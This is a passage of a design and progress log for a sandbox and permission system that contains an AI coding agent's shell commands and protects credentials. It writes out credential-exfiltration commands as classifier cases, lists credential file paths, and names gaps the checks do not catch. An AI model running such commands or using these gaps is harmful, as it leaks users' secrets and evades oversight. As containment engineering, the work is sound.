  Limit: a directory with the name `credentials` is taken for the file, unless it is written with a slash.

### Phase 2: policy and middleware [done]

- [x] policy files as package data, loaded and validated at start; policy hash in the trace `meta.json`
- [x] orchestrator lookup (mode, class); subagent profiles `none`, `read`, `scratch`
- [x] headless setting `--permissions strict|liberal` for `harness run`, recorded in the run's stamp;
  `unclassified` marker on the `permission` event; default `liberal`, stop without a sandbox, `--no-sandbox`
  gives `strict`
- [ ] [parked] the same setting for eval: the only suite (`loc`) runs the explorer, which has no shell.
  `run.json` and each task's `meta.json` carry the policy hash; the setting comes with the first suite that
  runs the orchestrator
- [x] the user file, for interactive sessions only
- [x] policy files as protected paths, for the shell and the file tools
- [x] middleware on `execute`: allow, interrupt, or refusal as a tool result
- [x] request text with the deciding part; refusal text with the accepted alternative
- [x] `permission` trace event
- [x] mode descriptions in the client say what each mode now asks for (moved here from phase 4, since the
  old ones had become wrong)
- [x] tests with the scripted model: a refused command comes back to the model and the next step differs; a
  subagent never raises an interrupt

As built (2026-12-25): `permissions/policy.yaml` and `policy.py` (decisions, `Gate`, loading),
`runtime/permissions.py` (middleware and the `interrupt_on` table), wired into `build_orchestrator`,
`run_subagent`, the ACP server and `harness run`. Tests: `tests/test_permissions_policy.py`,
`tests/test_permissions_runtime.py` (ACP session, headless run and subagent with the scripted model and a
real shell in a temporary workspace).

- **`harness run` stops without `--no-sandbox`** (until phase 5, which is built). This is Q6 applied before the sandbox exists: `liberal`
  is the default and needs a sandbox, there is none until phase 5, so every orchestrator run on the command
  line needs `--no-sandbox` and is `strict`. `--mode` is gone from `harness run`. A run with `--subagent`
  has no shell and is not affected.
- **File edits in a headless run** are allowed, as under the old `auto`; the policy has no row for them.
- **Events.** `permission` is one event per shell command (and per file write to a policy file): tool,
  command, effect, flags, parts with rule, the deciding part, decision (`allow`, `refuse`, `reject`),
  `decided_by` (`policy` or `user`), `marker`. The dialogue with the client keeps its old content under a
  new name, `permission_request`. `harness trace show` counts the decisions and lists those that are not a
  plain allow.
- **Flag `protected`.** The classifier marks a part that writes or deletes a policy file (also a parent
  directory, a matching glob, or inside `bash -c`); the policy has a row for it: `ask` in every interactive
  mode, `refuse` headless and for subagents. Not caught: a target that is not literal, and git commands
  that rewrite files (`git stash pop`, `git switch`).
- **Subagents.** A subagent with profile `none` gets no `execute` tool even if its code offers one. No
  subagent has a shell today, so `read` and `scratch` are exercised by tests only. `scratch` falls back to
  `read` unless the caller says the workspace is a scratch copy, which nothing does until X3.
- **The user file** may also replace a packaged table entry, not only add one. A file that does not
  validate stops `harness acp` at start with the entry named.
- **Left for phase 4, and done there:** the client shows the request under the title the ACP layer builds (the command);
  the text with the deciding part is in the request's description and in the trace, not on screen. The ACP
  layer still offers "always allow this exact command" for every class, `destructive` included, and its
  "always allow `write_file`" also covers a later write to a policy file.

Changed after the first sessions (2026-12-25). Two sessions on one project in `accept_edits` asked for 6 of
17 shell commands, where the old rule asked for all of them. Of the six, three came from
`export PATH=...` (node is not on the shell's `PATH`; open), two from a script written to `/tmp`, one from
`node -v`.

- **Writes and deletes below `/tmp` are `write`**, decided by the user (section "Paths"): `/tmp` is taken
  to be temporary state that can disappear with the session. Running a file from there
  (`node /tmp/check.mjs`) stays `unknown`: the directory is writable by everybody. Subagent profiles are
  unchanged and still refuse paths there.
- **The question names the worst part.** Where several parts needed the same decision, the first was
  named: "`PATH=...` cannot be classified" for a line that also had an `rm`. Now the part with the
  strictest class is named; the decision was right before and has not changed.

### Phase 3: credentials [done]

- [x] source list, masks, sinks; the `secret` flag in the classifier
- [x] credential sources of the workspace found once per session and passed to `classify()`; recursive
  reads and globs that cover one set `secret` unless excluded or masked
- [x] the same rule for `read_file`, `grep`, `read_span`
- [x] provider keys are not passed to the shell environment
- [x] logins of other tools (`gh`, `kubectl`, git, cloud tools, all ssh keys) are credential files too

As built (2026-12-25): `permissions/credentials.py`, the section `credentials` of `commands.yaml`, and
`tests/fixtures/shell_credentials.tsv` (about 250 commands: shows a credential, masks it, or neither).

- **A pipeline is followed stage by stage.** The flag is cleared by a later mask only while the content goes
  to standard output: `curl -d @.env URL | wc -l` and `cat .env | nc host 80 | wc -l` keep it.
- **`env`, `printenv`, bare `set` and `export -p`** are now `read` with the flag, not `unknown`, so
  `env | cut -d= -f1` needs no question.
- **Masks on `=` hold for files of NAME=value lines only.** `cut -d= -f1 server.key` prints the key, because a
  line without `=` passes whole. The list is `keyed` in the table; `.pypirc` and `.netrc` are not on it. Added:
  `grep -o '^[^=]*'`.
- **More exceptions than `.env.example`:** `.env.sample`, `.env.template`, `*.pub`. Directories of installed
  packages are not searched for sources; the certificates in them are not secrets.
- **What git ignores** is found out with the sources. ripgrep and the `grep` tool skip those files, so with
  `.env` in `.gitignore` a search with them is not asked for. `grep -r` does not skip them, so it is.
- **File names through a pipe:** `find . -name .env | xargs cat` and `find -exec` are seen.
- **`${KEY:+set}`, `${#KEY}` and `[ -n "$KEY" ]`** do not show the value and are what the refusal recommends.
- **The subagents' search tools** refuse a credential file named directly, and leave these files out of every
  content search, the pre-passes included.
- **The shell's environment** lacks the providers' keys and every variable from `~/.config/agent-harness/env`
  whose name looks like a credential. A project whose own tests need `OPENROUTER_API_KEY` has to get it another way.
- **Not caught:** a copy inside the workspace (`cp .env notes.txt`, then `cat notes.txt`), as the rule only
  speaks of files outside it; a tracked credential file in `git diff` or `git log -p` without its name.

Logins of other tools (2026-12-25): `cat` on `~/.config/gh/hosts.yml`, `~/.kube/config`, `~/.git-credentials` or
`~/.ssh/id_ecdsa` ran without a question in `ask`. Only the sandbox knew these places, and it closed them only while the
network was on, so their content could go to the model provider.

- **One place for both:** the section `credentials` of `commands.yaml` now has the sandbox's list too (`logins`). A test checks
  that every entry of it has something in `files`.
- **`files` names the secrets, not whole directories.** `~/.ssh/config`, `known_hosts` and `~/.config/gh/config.yml` stay
  ordinary reads with the network off. Added are the logins of git, gh, kubectl, Docker, AWS, Azure, gcloud and GnuPG, and
  the ssh keys of type ECDSA and DSA.
- **Follows from the list:** the file tools ask as well, headless runs refuse, and the sandbox hides the files with the
  network off too, whatever program reads them.
- **Not caught:** a login made after the session started is asked for when named, but not hidden from code. Tools that are
  not on the list can still be read, and so can a login that a variable moves elsewhere (`KUBECONFIG`, `HF_HOME`).
- **Added on the user's request the same day**, though the sandbox had not known them either: `.pgpass`, Cargo, Hugging Face,
  RubyGems, Vault, Terraform, Podman, `glab`, and the coding agents Claude Code, Codex and OpenCode.

- [x] A redirect behind `a && b > f` counts for `b` alone (2026-12-26). The grammar puts it around the whole list, so
  `cat .env && echo a > f` counted as a copy inside the workspace: it ran without a question in `accept_edits` and `auto`,
  outside the sandbox, and showed the values. Headless runs allowed it too, but their sandbox hides the file (not `env`).
  Found by comparing with CC Safety Net on commands from the SABER benchmark.
- [x] `chmod` that lets the group or others read a credential file is asked for, and refused without a user
  (2026-12-26): `chmod 644 .env`, `chmod g=u .env`, `chmod -R 755 .` with a `.env` below. It counted as an ordinary write, so
  `accept_edits` and `auto` ran it outside the sandbox without a question. A mode that the line does not show counts as
  opening. `chmod 600`, `go-r` and `+x` stay a write. Found by running the SABER commands with and without the sandbox.

Found on the way: deepagents offers a **`delete` tool**, which no rule covered; it ran without a question in
every mode, on policy files too. It is now decided like `rm`.

### Phase 4: ACP and "always allow" [review]

- [x] permission request shows parts and classes; "always allow" keyed by command and subcommand, stored per
  session

As built (2026-12-25): `HarnessServer` handles the requests itself in place of the stock ACP layer.

- The reason and the list of parts with their classes are in the request's content; the title is still the
  command. Verre does not show the content (seen on 2026-12-26), so the title now has the reason too, see below.
- "Always allow `touch`, `hostname` in this session" is offered when every part that needs the question is
  `write` or `unknown` and has a name. Never for `destructive`, `secret`, a policy file, `delete`, or a line with
  `eval` or `bash -c`. It is remembered with its class: `touch` allowed as `write` does not cover
  `touch "$X"`, which is `unknown`.
- Allowing `PATH=` settles the parts behind it that would not have been asked for on their own; the
  `export PATH=...` lines of the recorded sessions then ask once per session.
- `python -c` and `curl` can be allowed too, which covers any code or any address. The option names them.
- File edits are remembered per tool, as before.
- Kept in memory: a session reopened after a restart asks again.
- After the first use in a client (2026-12-25): a recursive `grep` that covers `.env` was asked for with the reason cut
  off. The question now starts with "This search includes `.env`, so matching lines would show its values". When the
  user rejects a question about a credential, the model gets the reason and the form that works (`--exclude=.env`).
  The orchestrator's prompt says to search with `grep` (the tool), `rg` or `git grep`, which skip ignored files.

- [ ] [review] A change of the mode reaches the running turn (2026-12-26). It used to wait for the next prompt, while the
  request was built with the new mode: it then gave no reason and offered "always allow `execute`". Now the mode is taken
  over with each answer of the model, and all calls of that answer are asked about and run in it. An open request stays.
- [x] The title of a request starts with the reason (2026-12-26): "This search includes `.env`, so matching lines
  would show its values. Execute: `grep ...`". Verre shows the title alone, so the reason in the content did not reach the
  user. The command is never shortened. An edit that the mode asks about has no reason and keeps its title.
- [x] names for "always allow" that say what the command does

Changed on 2026-12-25. For a program that is not in the tables the name was the program and the next word, or the program alone if an option
came next. So "always allow" for `kubectl -n shop get pods` was remembered as `kubectl` and covered `kubectl -n shop delete deployment web`; `aws s3 ls` covered
`aws s3 rm`, and `gh pr diff` covered `gh pr merge`.

- **Without knowledge of the program** the name is all words up to the first option. If a word follows an option, the command can only be allowed once.
- **For `kubectl`, `aws`, `gh` and `hf`** the section `always_allow` of `commands.yaml` says which words are the subcommand, which options choose the
  target or the login (they become part of the name), and what is never remembered. A line that mentions a variable such as `AWS_PROFILE` can only be allowed once.
- **`git -C DIR push`** and the like, with an option before the subcommand that the tables do not know, can only be allowed once.
- **`curl` and other programs without subcommands** keep the program as the name, and so do scripts of the project given by path.
- **Decisions are unchanged**: compared for the lines of the test corpora in `ask`, `accept_edits`, `auto` and `strict`. Such a command keeps its wide
  name for recognizing that it uses the network (`Part.once`).
- **Not covered:** the target can also change without being named: another terminal switches the current context, `cd` to another repository
  before `gh`, or an address in place of a number. The price is more questions for tools that the tables do not know.

### Phase 5: local sandbox [done]

- [x] `SandboxedShellBackend`: one description of the limits; Seatbelt profile on macOS, `bwrap` arguments
  on Linux
- [x] credential sources and policy files unreadable; network off unless the run asks for it
- [x] approved commands that must leave the sandbox run outside it
- [x] tests on both platforms: write outside the workspace, read of `.env`, network, each denied; the test
  suite of a fixture repository still passes inside. Pass on macOS 27.3 and Ubuntu 26.04
- [x] check `bwrap` on the benchmark host. It works there (Ubuntu 26.04), so the Landlock helper is not needed

As built (2026-12-25): `runtime/sandbox.py`, `tests/test_sandbox.py`. The sandbox is tried once per process
with an empty command, so an installed `bwrap` that may not create a namespace counts as missing.

- **Interactive sessions** (changed by phase 7) run commands of class `read` in the sandbox and everything else
  that the mode or the user allows outside it. This is narrower than "a second line under the table": with `accept_edits` a project's
  tests run without a question, and inside they would lose the network and `.env` with nobody asked. The gain
  that the section names, that a wrong `read` entry cannot write, is there.
- **A masked read is let through.** `cut -d= -f1 .env` is what a refusal recommends, and would fail on an
  unreadable file. For a line that is `read` as a whole, the files it masks are readable for that command.
- **`.env` cannot be moved or linked either**, otherwise `mv .env x && cat x` reads it. `ls -l` works.
- **Policy files** are unreadable without a user, and only unwritable in an interactive session, where the policy
  allows `cat` on them. A headless run on this repository can therefore not run its own tests.
- **`/tmp` on macOS** cannot be written inside: the temporary directory of the run is `$TMPDIR`. With `bwrap` it
  is mounted on `/tmp`. A command that fails on a limit gets a line that says what the limits are.
- **File tools** run in the harness process, outside the sandbox. In a sandboxed run they refuse a path outside
  the workspace and the temporary directory.
- **Also closed:** signals to other processes, Apple events, the sockets of Docker and Podman, the ssh agent.
  The rule for Apple events is in the profile but has not been tried.
- **Caches in the home directory** cannot be written, so they are redirected to the temporary directory. A
  project must be installed before the run (`uv sync`), or the run needs `--network`.
- **`.git/hooks` and `.git/config` are read-only** (decided by the user on 2026-12-25), also those of
  submodules: what a command writes there would run outside the sandbox the next time the user calls git. `.git`
  cannot be moved, and `.git/commondir`, which would point git elsewhere, cannot be made; `bwrap` cannot
  block a file that does not exist, so there it is removed when the command ends. Commit, branch, merge and stash work; `git config`,
  `git remote add` and `git branch -u` fail inside. A workspace that is no repository yet has no such limit, so
  that `git init` works. Hooks kept in the workspace itself (`core.hooksPath`, `.husky/`) stay writable like
  other project code.
- **Linux run (2026-12-25):** the whole suite passes there. It showed that the `delete` tool took a file in a workspace
  below `/tmp` for temporary, so that `strict` let it go (on macOS too); fixed. Tried by hand: `npm ci`, `uv sync`,
  Node, Python, curl and git with and without the network; no access to the X11 socket, `/run/user`, processes of the
  machine, or `~/.ssh` with the network on.
- **Rootless Podman** on the benchmark host: its socket would let a command start programs outside. It is below
  `/run/user`, which `bwrap` replaces; `docker run` and the API fail inside, with and without the network.
- **Background processes** end with the command under `bwrap`, which has a process namespace; on macOS they go on. A
  development server for later commands has to run outside the sandbox on Linux.
- **Not covered:** credential files of other projects (`~/other/.env`) are recognized by the classifier when
  named, but the sandbox only hides those of the workspace and the usual ones in the home directory.

### Phase 6: measurement [doing]

- [x] run the classifier over the `execute` calls of recorded traces: share of `unknown`, questions per turn
  before and after, by mode
- [x] review of every `read` decision in that sample by hand, once
- [x] list of `unclassified` and refused commands by frequency, as suggestions for table entries
- [ ] replay over `liberal` traces: share of commands and of tasks that `strict` would have refused. The report
  has it; there are no `liberal` traces yet
- [ ] [parked] the same eval tasks under `strict` and `liberal`: difference in solve rate. Needs a suite that runs the
  orchestrator (stage 7 of `implementation_stages.md`)

As built (2026-12-25): `harness trace permissions [SESSION ...] [--reads]`. Over the traces on this machine,
55 shell commands in 4 turns of 4 sessions, all of them interactive and nearly all on one project:

| | |
|---|---|
| `read` / `write` / `unknown` / `destructive` | 34 / 2 / 18 / 1 |
| questions per turn in `ask` | 13.8 before, 5.2 now |
| questions per turn in `accept_edits` | 13.8 before, 4.8 now |
| questions per turn in `auto` | 0 before, 0.2 now; 0.8 with phase 7, which asks for `curl` |
| `strict` would refuse | 19 of 55 commands, in 2 of 4 sessions |

16 of the 18 `unknown` commands set `PATH`, because `node` is not on the shell's `PATH`: that is worth more than
any table entry. The rest are `node -e`, `node -v`, `curl`, `npx tsx`, `npx next`, `pkill`. The 34 `read`
decisions were read through by Claude: none changes anything or shows a credential. Four turns are too few to
say more.

### Phase 7: network and credentials for code in interactive sessions [done]

Asked for by the user on 2026-12-25. A test run that nobody was asked about could read `.env` and send it. The class
of `npm test` cannot show that, but the sandbox can hold it, if it is known what the command may have.

- [x] two permissions, network and the workspace's credential files, that the sandbox enforces per command
- [x] table of commands that need the network, installers that get it, and commands that may run twice
- [x] question to run again after a failure in the sandbox; `access` argument for the agent; "always allow"
- [x] localhost apart from the network: open to these commands without a question
- [x] writing git hooks or configuration is asked for in every mode (flag `git_config`)
- [x] safe commands of a tool use its own login without the sandbox in the way (`hf download`, `gh pr view`)
- [ ] [dropped] known values of `.env` removed from the output; then `.env` without network needs no question (*2026-12-28: secret redaction shipped in `content_filters_concept.md` Phase 1; `.env` access remains explicitly gated*)

*Deprecation note (2026-12-28):* Three parts of Phase 7 are superseded: (1) unscoped `gh`/`hf` "own login" commands no longer run silently outside the sandbox—PR #41 requires explicit `services.github`/`services.huggingface` entries in `scope.yaml` and otherwise prompts once; (2) shared host `/tmp` writing in interactive sandboxes is superseded by [local_sandbox_allowlist_concept.md](local_sandbox_allowlist_concept.md); (3) reactive stderr-scraping rerun prompts are deprecated in [permission_policy_simplification_concept.md](permission_policy_simplification_concept.md).

| Network | Credentials | Decision |
|---|---|---|
| no (this machine only) | no | runs, if the mode allows the class |
| no | yes | asked, until the output is redacted |
| yes | no | runs for a listed installer (`npm ci`, `uv sync`), asked otherwise |
| yes | yes | asked, and the question says that the code could send the credentials |

**A wrong guess costs a question, not a leak.** The tables only choose what a command starts with. A command that is
not listed starts with neither, and fails if it needed more.

As built (2026-12-25): `permissions/access.py`, section `access` of `commands.yaml`, `tests/test_access_runtime.py`.

- **What is held:** in `accept_edits` and `auto`, every line with code that nobody was asked about: runners, scripts
  and, in `auto`, commands that are not classified. What the user approved by its command line runs outside as
  before, and so do plain writes (`git commit`, `mkdir`). Changed on 2026-12-27: a line with code that `ask` mode asks about only
  because it may write stays in the sandbox after a yes ([java_projects_concept.md](java_projects_concept.md), phase 2).
- **`PATH=...`:** allowing it does not let the code after it out of the sandbox.
- **One line, one sandbox:** `npm ci && npm test` is asked for, because the tests would get the network too.
- **An installer** is recognized by its text: with an unlisted option, a package name or a variable set in front
  (`UV_INDEX_URL=...`) it is an ordinary command. It cannot read credential files, nor, like any command with
  the network on, `~/.ssh`, `~/.aws`, `~/.config/gh` and the like. Since 2026-12-27 installers get package registries through a gateway
  instead of the network, and lookups (`npm view`, `npm audit`) with them: [registry_logins_concept.md](registry_logins_concept.md).
- **`auto` asks for `curl`, `git push`, `docker`** and other commands that are known to use the network. That is
  a change: they ran without a question.
- **Failures are recognized by their output** (Python, Node, curl, git, uv, npm were tried). For `npm test | tail`,
  where the exit code says nothing, the output alone counts.
- **Running twice** is offered for tests, builds, linters and installers only. For other commands, the agent is told
  about `access` and not to repeat what took effect.
- **Remembered** per command name: `npm test` with the network, for the session.
- **Localhost** is always open to these commands: listen on any interface, connect to servers on this machine, and
  Unix sockets in the workspace and `$TMPDIR`. Other machines and name lookups stay closed, since a looked-up name can
  carry data. Tried on macOS with Python and Node. With `bwrap` a command has its own loopback, so it reaches the servers
  it started, not a database that already runs. `harness run` is unchanged: no localhost either without `--network`.
- **Git hooks and configuration** (decided by the user on 2026-12-25): asked for in `ask`, `accept_edits` and `auto`,
  never remembered, and refused without a user. Holds for the file tools and the shell: `.git/hooks`, `.git/config`,
  the same files of submodules and worktrees, `.git` as a whole, links to them, and `git config` unless it only reads.
- **`/tmp`** can be written in these runs, unlike in `harness run`.
- **Without a sandbox** nothing changes: installers are asked for, and code runs as before.

**Commands that may use their tool's login** (2026-12-25, asked for by the user). With the logins hidden, `hf download` could not get a
gated model unless the user approved the line. The table `own_login` in `commands.yaml` lists commands and the arguments that are safe.
Since phase 1 of [infrastructure_plugins_concept.md](infrastructure_plugins_concept.md) these commands are in the plugins `gh` and `hf`, and that table is gone.

- **Safe** means: it only gets something, from the one service the login is for; no listed argument names another server, shows
  the login or starts a program; and it writes only to its own cache or to a directory in the workspace or below `/tmp`.
- **On the list:** `hf download`, `hf auth whoami`, `hf models|datasets info|ls`, and viewing and listing pull requests, issues, runs,
  releases and repositories with `gh`. The reads run without a question in every mode, `hf download` where the mode allows writes.
- **They run outside the sandbox.** Giving a sandboxed command its login file is not enough: on macOS `gh` keeps the token in the
  keychain, and `hf` writes to a cache in the home directory. So "only its own login" rests on the program and the listed
  arguments, not on the system. It is the rule `ps` and local `curl` already have: the whole line has to be literal.
- **The program has to be installed outside the workspace and `/tmp`**, else the agent could put its own `gh` there. An `hf` from the
  project's `.venv` is asked for.
- **Anything else** (`hf upload`, `gh pr merge`, `gh api`, `--token`, an address in place of a number) is asked for, also `hf` in `auto`.
- **Left out:** `git fetch` (the address comes from the repository), `kubectl get` (its configuration can start programs, and it shows
  secrets), `aws`, `gcloud` and `az` (too many commands that show keys). They are asked for, as before.
- **Without a user** nothing changes: `harness run` never leaves the sandbox, so it has no logins.
- What `gh` shows was written by others and reaches the model without a question, as with web fetch.

Limits:

- An installer, or code that was given the network, can send the source code and any file in the home directory that
  is not on one of the two lists.
- Two steps can do what one may not: a copy of `.env` in the workspace (`cp .env x`, or a file written by code that was
  given `.env`) can be read by a later command with the network.
- Git commands that write the configuration as a side effect (`git branch -u`, `git switch -c x origin/x`) are not
  asked for: they set a branch's upstream, not a program. Hooks that live among the project's files (`.husky/`,
  `core.hooksPath`) can be edited like other code, and `git commit` runs them outside the sandbox.
- A server on this machine may pass on what it gets: a proxy, or a development server that logs elsewhere. A test can
  also change a local database, as it could before.
- A command in the background (`npm run dev &`) returns at once with success, so its failure is not seen.
- Downloads are not kept between sessions, since the caches in the home directory cannot be written.
- With `bwrap` a server outside the sandbox looks like one that is not running, except for `curl` (phase 11). No question comes up, but the agent is
  told that only servers of the command itself can be reached, and can ask for the network.

### Phase 9: what two long runs were asked for [done]

2026-12-27, sessions `9bbcb40e` (a Python package) and `62325150` (a Java one), 263 commands in 7 turns: 74 questions, all approved.
Replayed in `accept_edits`, the questions per turn go from 15.4 to 8.4.

- [x] **A list before a pipe.** In `a && b 2>&1 | c` the grammar puts the whole list into the pipe; for the shell only `b` is in it. So a
  `cd /tmp/x` did not hold for the `rm` after it, which was then asked for as `destructive`. It was also unsafe: `cat .env && ls 2>&1 | wc -l`
  counted as masked by `wc`, and ran in `auto` without a question although it prints `.env`.
- [x] **A redirect behind the word of a here-document** (`python3 - <<'X' 2>&1 | tail`) is an error in the grammar. It is read with the
  redirect in front, which means the same. A `;` directly behind the word stays an error, and is asked for.
- [x] **Python with code from `/tmp`** (`python3 /tmp/x.py`, `/tmp/env/bin/python`, `PYTHONPATH=/tmp/stub`) runs in the sandbox like code of the
  project, and is `unknown` where there is none. Before, a yes let it run outside the sandbox. `PYTHONPATH` within the workspace, `-W error`,
  `.venv/bin/python`, `-m` with a module of the project, `venv`, `py_compile`, `pyflakes` and `doctest` are code of the project.
- [x] **`pip install` into an environment and `uv pip install`** ask for the package registries and run in the sandbox. `python3 -m pip install`,
  which has no environment of its own, is asked for as before.
- [x] **`timeout 60 CMD`** changes nothing for `gh` and for installers.
- [x] `jar`, `javap`, `strings`, `unzip -l` and `-p`, `git config user.name`, `gh auth status`, `io.StringIO`. Unpacking (`unzip`, `jar xf`) is still asked for.
- [x] **`git push`** is still asked for, and the question names the address, says if it is not that of `origin`, and quotes the refusal of an earlier
  push in the turn. "Always allow" for `git push` does not cover another address.

Still asked for: scripts that change `sys.path` or import `tempfile`, installed programs by path (`/tmp/env/bin/tool`), and `rm` after `cd /tmp/x && a; `,
where the `cd` may have failed.

### Phase 11: `curl` to this machine from inside `bwrap` [review]

2026-12-28. With `--unshare-net` a command has a loopback of its own, so a line with `curl localhost` ran outside the sandbox, where only the
reading of its text held it. The real network inside is no way out, since `bwrap` cannot limit it to this machine.

- [ ] [review] **A proxy for one command.** `curl` takes `ALL_PROXY=socks5h://localhost/path/to/socket`, also for `localhost`. The socket is in the
  directory of the one command, and the proxy behind it connects only to this machine, on the ports that the line names. The network of the
  command stays off. The variables of other proxies are unset for it, and the command itself is not changed.
- [ ] [review] **Not for a line that runs code** (`npm run dev & curl localhost:3000`): it means the server that it starts, which is inside.
  An accepted script (`curl ... | python3 -c ...`) starts none. So a POST with one behind it is no longer asked for.
- [ ] [review] **If no server answers**, `curl` fails with 97 and speaks of a proxy, not with 7. The agent is told which port was silent.

As built: `runtime/local.py`, `local_ports` in `permissions/access.py`, `ShellAccess.ports`. Tried with `curl` 8.18 and `bwrap` 0.11.1 on Ubuntu 26.04.

Limits: needs `curl` 7.84; with an older one, or a `TMPDIR` too long for a socket, the line runs outside as before. A line that only sends something
(`curl -d`) is a plain write, and runs outside on both systems like `mkdir`. A `~/.curlrc` with a proxy wins over the variable, and then `curl`
reaches nothing. `ps`, `pgrep` and `lsof` still run outside. Other programs (`wget`, a script) do not get this way.

### Phase 10: `curl` by host, and programs behind a `cd` [done]

2026-12-28, from session `724c8a4e` (a viewer built with Tauri, then with Kotlin), 29 questions.

- [x] **`curl` by host** (decided by the user on 2026-12-28: this machine is usually fine, getting something from package repositories is
  common, a random other server is asked for). "Always allow" for a POST to `localhost` was remembered as `curl`, and so covered uploads to any host.

  | Host | Class | Remembered as |
  |---|---|---|
  | this machine, only getting | `read`, as before | `curl localhost` |
  | this machine, sending (`-X`, `-d`, `-F`, `-T`) | `write` | `curl localhost` |
  | a package repository, GET or HEAD over HTTPS | a lookup like `npm view`: in the sandbox, through the gateway | `curl HOST` |
  | any other host | asked for | `curl HOST`, or `curl POST HOST` if it sends something |
  | cannot be told, or several hosts | asked for | not remembered |

  Code of the project may talk to servers on this machine without a question already, so `curl` gets nothing that `npm test` does not have.
  The gateway enforces the second half: a redirect to another host and any method but GET and HEAD are refused there.
  The repositories are a list of their own in `commands.yaml` (`access.gateway.repositories`), without GitHub: anybody can put a file there.
  A proxy variable in the line (`http_proxy=... curl localhost`) was not noticed, and is asked for now.
  As built: `permissions/curl.py`, `_curl` in `permissions/classifier.py`. Tried on macOS with the real gateway: Maven Central, npm and PyPI
  answer, `example.com` and a PUT are refused. Not tried on Linux.
- [x] **`../../gradlew build` on the line after `cd server && ...`** was "given by path", and a yes let it run outside the sandbox. The `cd` may
  have failed, and then the path leads out of the workspace. If there is no such file outside, nothing else can start, so it counts as the
  project's own (`_starts_inside`). The same for `node_modules/.bin`.

Limits: a service on this machine can have power of its own (a Docker API on a TCP port, `kubectl proxy`), which a POST now reaches without a question
where writes run. `wget` is still remembered for all hosts.

### Phase 8: fewer questions about commands that only read [doing]

Asked for by the user on 2026-12-25, after a question about `git grep x $(git rev-list --all)`: nothing in it is
dangerous, but the expansion could have contained the option `-O`, which starts a program.

- [x] levels for what `$(...)` and a variable can expand to (section `shapes` of `commands.yaml`)
- [x] commands that cannot be classified are tried read-only, and asked about only if they need more (macOS)
- [ ] [dropped] the same on Linux: `bwrap` does not report what it denied, so a hidden failure would go unnoticed (*2026-12-28: speculative read-only trials are deprecated on both platforms in favor of explicit `scope.yaml` and narrow containment; see `local_sandbox_allowlist_concept.md` and `permission_policy_simplification_concept.md`*)

**What an expansion can look like.** `token` (numbers, hashes) and `words` (no word starts with a dash) are safe as an
argument, `lines` (no line starts with a dash) only in quotes, everything else never. `head`, `sort` and `uniq` keep the
level of their input, `wc -l` makes a number of anything. The levels only rule out hidden options: they say nothing about
which files are named, so `rm "$(pwd)/x"` is as destructive as before. Names of branches and tags are not on the list: git does
not create one that starts with a dash, but a clone can bring one along (tried).

**Trying a command read-only.** The user's two concerns were failures that stay hidden, and commands that wait or retry.

- Every denial is written to the system's log with a tag of the trial. The harness follows the log, stops the whole
  command at the first one, and drops its output. So `touch x 2>/dev/null | wc -l`, which exits with 0, is
  noticed, and `curl --retry 5` ends after 0.2 s instead of 31 s.
- A result counts only with proof that the log was followed: the harness causes a denial before and after the command
  and waits until each shows up. If one does not, the user is asked.
- Killing the process from the profile (`send-signal`) was tried first and dropped: in a pipeline only one process
  dies, and each kill leaves a crash report.
- Waiting for something else ends after 30 seconds, with the question.
- The profile denies by default. The clipboard, the keychain, preferences and starting applications are closed.
- Not tried: a line with a part that is known to write, use the network or show a credential; one that leaves a program
  in the background; `test -w`; and a call for which the agent asks for `access`.
- After approval the command runs from the start, as it did before. The trial had no effect that could repeat.

Measured on the recorded sessions (118 commands, `accept_edits`): 60 are asked for, 33 of them can be tried, and 24 of
these ended without a denial when replayed. That leaves 36 questions instead of 60. The sample is small and from few sessions.

As built (2026-12-25): `runtime/trial.py`, `Seatbelt.trial_profile`, `tests/test_trial.py`, trace event `sandbox_trial`.
Bash here-documents after a `cd` out of the workspace failed in the sandbox of phase 5 as well; fixed for both.

Limits:

- A program that asks whether it may write (`access(2)`) is told no, and that is not logged. The common spellings in the
  command line are not tried, but a script that does it inside may take another path.
- A program with special rights that is not one of the system's is logged without the tag, so a trial can be stopped by
  one that another application starts. That costs a question.
- What the command reads goes to the model provider, as with `cat`. Credential files and logins are closed.
- The format of the log and the profile language are not documented by Apple. A self-test at the start of a session turns trials
  off if either stops working.

After the first use in a client (2026-12-25, one session, 47 commands, no wrong result found in the output of a trial):

- [x] `PATH` of the user's login shell for shell commands (`runtime/terminal.py`), asked once per session
- [x] services of macOS closed in every sandbox, not only in a trial
- [x] `curl` to this machine, `ps` and `lsof` are reads
- [x] `pkill` of a development server that the agent started (`runtime/processes.py`)

- **`PATH`:** nearly every question named `export PATH=.../node/bin:$PATH`, because a client started from the Dock has no
  `node`. The shell is started as for a terminal (`-i -l`) in the project's directory, which covers fnm, nvm, Volta and
  what the start files add by hand. Relative entries are dropped. `PATH=...` with only directories that are in it already
  is no longer asked for. Headless runs keep the `PATH` they are started with.
- **Wording:** a question named `PATH=` though that was allowed for the session, and `tail` as asking for the network.
  It now names a part that is not allowed yet, and the command that needs the network.
- **`npm view`, `npm audit`** and the like are known to use the network, so they are not tried first (changed below).
- [x] **`npm audit`, `npm view`, `npm outdated`** and the same for `pnpm` (2026-12-27, from pull request #23) run in `accept_edits` and
  `auto` without a question, like an installer: in the sandbox, with the package registries through the gateway. In a session that fixed
  `npm audit` findings, 15 of 17 questions were about `npm` or `pnpm`. Only listed options, and words that look like a package name,
  a version or a field: no address, directory or unknown variable. A name can carry data to the registry, as a web search can.
  `npm ls`, `npm why` and `npm -v` are reads; `pnpm ls` runs in the sandbox, since pnpm loads code of the project.
  `echo "exit=$?"` and a `PATH` with known directories no longer count as setting a variable. A loop over names that the line shows
  (`npm view "$p"`) and a script that only reads next to it are fine too.
- **Services:** an allowlist (names of users, log, notifications, watching files; with the network also name servers and
  certificates). Tried with Python, Node, npm, tsc, clang, Go, Rust, Ruby, git, make, and curl over HTTPS. Swift scripts
  fail in the sandbox with or without it.
- **`curl` to this machine** is a read if every address is literally `localhost`, `127.0.0.1` or `[::1]` up to the slash after
  the port, the method is GET or HEAD, and every option is on a short list. Not `-L`, which follows a redirect elsewhere. A
  GET counts as a read, also where a development server does more on one. `-o` only to /tmp, as a write. Sending something: phase 10.
- **`ps`** is asked for with `-E` or `e`, which show the environment of programs. Command lines are shown, and with them a key
  that somebody passed as an argument.
- **Outside the sandbox:** `ps` cannot start in Seatbelt. In `bwrap`, `ps` and `lsof` show only the sandbox's own processes
  without an error (3 of 368), and `curl` finds no server (it does since phase 11). So these run outside if the whole line is a literal read; a
  line with a variable or with code is asked for, and the answer is not remembered.
- **`pkill` and `kill`** (decided and built 2026-12-25). In the recorded sessions 8 lines stop something, and 6 of them start
